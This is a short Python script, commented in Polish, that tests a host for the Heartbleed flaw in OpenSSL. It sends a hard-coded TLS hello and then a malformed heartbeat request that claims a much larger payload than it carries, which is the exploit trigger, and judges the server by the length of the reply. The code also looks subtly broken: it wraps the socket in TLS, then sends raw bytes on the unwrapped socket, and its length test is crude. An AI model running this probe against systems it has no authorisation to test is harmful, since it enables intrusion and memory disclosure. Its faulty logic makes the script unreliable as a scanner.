
#!/usr/bin/env python3
import socket
import struct
import ssl

# Zgłoszenie podatności, jeśli serwer odsyła więcej niż 3 bajty
def is_vulnerable(host, port=443):
    hello = bytes.fromhex(
        "16 03 02 00 dc 01 00 00 d8 03 02 53 43 5b 90"
        "4b 90 6a b1 8b 60 93 91 4a c0 73 0d 66 34 3b"
        "c0 77 88 9a 12 13 14 15 16 17 00 00 66 c0 14"
        "c0 0a c0 22 c0 21 00 39 00 38 00 88 00 87 c0"
        "0f c0 05 00 35 00 84 c0 12 c0 08 c0 1c c0 1b"
        "00 16 00 13 c0 0d c0 03 00 0a c0 13 c0 09 c0"
        "1f c0 1e 00 33 00 32 00 9a 00 99 00 45 00 44"
        "c0 0e c0 04 00 2f 00 96 00 41 c0 11 c0 07 c0"
        "0c c0 02 00 05 00 04 00 15 00 12 00 09 00 14"
        "00 11 00 08 00 06 00 03 00 ff 01 00 00 49 00"
        "0b 00 04 03 00 01 02 00 0a 00 34 00 32 00 0e"
        "00 0d 00 19 00 0b 00 0c 00 18 00 09 00 0a 00"
        "16 00 17 00 08 00 06 00 07 00 14 00 15 00 04"
        "00 05 00 12 00 13 00 01 00 02 00 03 00 0f 00"
        "10 00 11 00 23 00 00 00 0f 00 01 01"
    )

    # Zapytanie Heartbeat
    heartbeat = bytes.fromhex(
        "18 03 02 00 03 01 40 00"
    )

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(5)
    try:
        print(f"[*] Łączenie z {host}:{port}...")
        s.connect((host, port))
        ssl_sock = ssl.wrap_socket(s, ssl_version=ssl.PROTOCOL_TLSv1)
        s.sendall(hello)
        s.sendall(heartbeat)

        print("[*] Wysłano zapytanie Heartbeat, oczekiwanie na odpowiedź...")
        data = s.recv(4096)
        if len(data) > 3:
            print("[+] POTENCJALNA podatność na Heartbleed!")
            return True
        else:
            print("[-] Serwer prawdopodobnie NIE jest podatny.")
            return False
    except socket.timeout:
        print("[!] Timeout – brak odpowiedzi.")
    except Exception as e:
        print(f"[!] Błąd: {e}")
    finally:
        s.close()
    return False

# Przykład użycia
if __name__ == '__main__':
    target = input("Podaj adres hosta (np. example.com): ").strip()
    is_vulnerable(target)


